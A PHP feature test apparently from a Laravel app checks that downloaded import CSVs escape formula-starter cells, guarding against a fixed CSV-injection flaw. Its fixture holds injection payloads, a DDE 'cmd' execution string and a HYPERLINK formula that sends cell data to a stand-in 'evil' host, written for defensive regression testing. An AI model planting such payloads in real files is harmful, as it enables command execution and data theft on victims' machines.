<?php

namespace Tests\Feature\Importing\Ui;

use App\Enums\FileStorage;
use App\Models\Import;
use App\Models\User;
use Illuminate\Support\Facades\Storage;
use League\Csv\Reader;
use Tests\TestCase;

/**
 * UploadedFilesController@downloadImport previously streamed the raw
 * CSV straight back via response()->download() / S3 temporaryUrl(),
 * skipping StorageHelper::downloader()'s EscapeFormula pass. A user
 * with import permission could upload a CSV with formula-starter cells
 * (=, +, -, @, tab, CR) and have those evaluated on a superuser's
 * machine when they re-downloaded the import.
 */
class ImportDownloadCsvFormulaEscapeTest extends TestCase
{
    private function putImport(string $csv): Import
    {
        Storage::fake();

        $import = Import::factory()->asset()->create();
        Storage::put(
            FileStorage::Imports->privateStorageKey().$import->file_path,
            $csv,
        );

        return $import;
    }

    public function test_download_escapes_formula_starter_cells(): void
    {
        $import = $this->putImport(
            "name,payload\n"
            ."harmless,plain text\n"
            ."exploit,\"=cmd|' /C calc'!A0\"\n"
            ."plus,\"+HYPERLINK(\"\"http://evil\"\"&A1,\"\"click\"\")\"\n"
            ."at,@SUM(1+1)\n",
        );

        $response = $this->actingAs(User::factory()->superuser()->create())
            ->get(route('imports.download', $import->id))
            ->assertOk();

        $body = $response->streamedContent();

        $this->assertStringContainsString('`=cmd', $body);
        $this->assertStringContainsString('`+HYPERLINK', $body);
        $this->assertStringContainsString('`@SUM', $body);
        $this->assertStringNotContainsString(',=cmd', $body);
        $this->assertStringNotContainsString(',+HYPERLINK', $body);
        $this->assertStringNotContainsString(',@SUM', $body);
    }

    public function test_download_preserves_harmless_rows(): void
    {
        $import = $this->putImport("name,payload\nharmless,plain text\n");

        $body = $this->actingAs(User::factory()->superuser()->create())
            ->get(route('imports.download', $import->id))
            ->assertOk()
            ->streamedContent();

        $rows = Reader::createFromString($body)->getRecords();
        $rows = iterator_to_array($rows);

        $this->assertSame(['name', 'payload'], $rows[0]);
        $this->assertSame(['harmless', 'plain text'], $rows[1]);
    }

}
